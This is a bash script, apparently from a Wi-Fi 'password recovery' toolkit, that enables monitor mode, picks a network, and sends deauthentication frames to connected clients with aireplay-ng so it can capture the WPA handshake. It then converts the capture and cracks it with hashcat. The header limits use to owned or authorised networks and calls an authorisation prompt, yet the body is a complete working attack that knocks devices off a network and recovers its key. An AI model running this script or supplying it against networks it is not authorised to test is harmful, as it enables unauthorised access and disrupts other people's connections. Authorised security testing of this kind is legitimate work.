#!/usr/bin/env bash
#
# air-recover.sh — local Wi-Fi password recovery, DEAUTH method.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
# See README.md. The fake-hotspot alternative is ./hotspot.sh.
#
# Flow: monitor mode -> scan top 10 -> pick -> deauth-assisted handshake capture
#       -> [yes] convert to .hc22000 -> [yes] crack (choose an attack strategy)
#
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib.sh
source "$HERE/lib.sh"

IFACE="${1:-$IFACE}"
DEAUTH_COUNT="${DEAUTH_COUNT:-5}"        # deauth packets per round (0 = passive only)

trap cleanup EXIT
trap 'exit 130' INT TERM

need sudo airmon-ng airodump-ng aireplay-ng hcxpcapngtool hashcat
[[ -e "/sys/class/net/$IFACE" ]] || die "interface not found: $IFACE"

confirm_authorised

log "Enabling monitor mode on $IFACE..."
sudo airmon-ng check kill >/dev/null 2>&1 || true
MON_IFACE="$(start_monitor "$IFACE")"
log "Monitor interface: $MON_IFACE"

# Pick a target, then find out how many devices are actually connected before
# spending any rounds — a deauth only produces a handshake when there's a client
# to kick off. With zero clients you can run anyway, abort, or jump straight back
# to the network list and try another one — all without dropping monitor mode.
while :; do
    scan_and_select
    count_clients
    [[ "$CLIENT_COUNT" -gt 0 ]] && break

    case "$(ask_ynp "No clients seen on '$ESSID'. [Enter/y] run rounds anyway  [n] abort  [p] pick another network")" in
        y) break ;;
        p) log "Back to the network list — try a different Wi-Fi."; continue ;;
        *) die "aborted — reconnect a device to '$ESSID', then retry" ;;
    esac
done

log "Capturing handshake. A short deauth each round nudges a connected device to"
log "reconnect, which puts the WPA 4-way handshake on the air to be captured."
sudo airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
    --write "$CAP" --output-format pcap "$MON_IFACE" >/dev/null 2>&1 &
PIDS+=("$!")
countdown 3 "Warming up capture"

GOT=0
for ((r=1; r<=CAP_ROUNDS; r++)); do
    log "Round $r/$CAP_ROUNDS — deauthing '$ESSID' ($BSSID, ch $CHANNEL), ${CLIENT_COUNT} client(s) known"
    if [[ "$DEAUTH_COUNT" -gt 0 ]]; then
        if [[ "$CLIENT_COUNT" -gt 0 ]]; then
            # targeted deauth: hit each associated station directly (most reliable)
            for sta in "${CLIENTS[@]}"; do
                log "  -> deauth $DEAUTH_COUNT to client $sta on $BSSID"
                sudo aireplay-ng --deauth "$DEAUTH_COUNT" -a "$BSSID" -c "$sta" \
                    "$MON_IFACE" >/dev/null 2>&1 || true
            done
        else
            # no known clients: fall back to a broadcast deauth
            log "  -> broadcast deauth $DEAUTH_COUNT to $BSSID (no known clients)"
            sudo aireplay-ng --deauth "$DEAUTH_COUNT" -a "$BSSID" \
                "$MON_IFACE" >/dev/null 2>&1 || true
        fi
    fi
    countdown "$ROUND_SECS" "Listening for handshake"
    latest="$(ls -t "$CAP"-*.cap 2>/dev/null | head -1 || true)"
    if [[ -n "$latest" ]] && have_handshake "$latest"; then GOT=1; PCAP="$latest"; break; fi
done
[[ "$GOT" -eq 1 ]] || die "no handshake captured — make sure a device is connected to '$ESSID', then retry"
log "Handshake captured: $PCAP"

convert_gate || exit 0
crack_gate
log "Done. Files in: $SESSION"
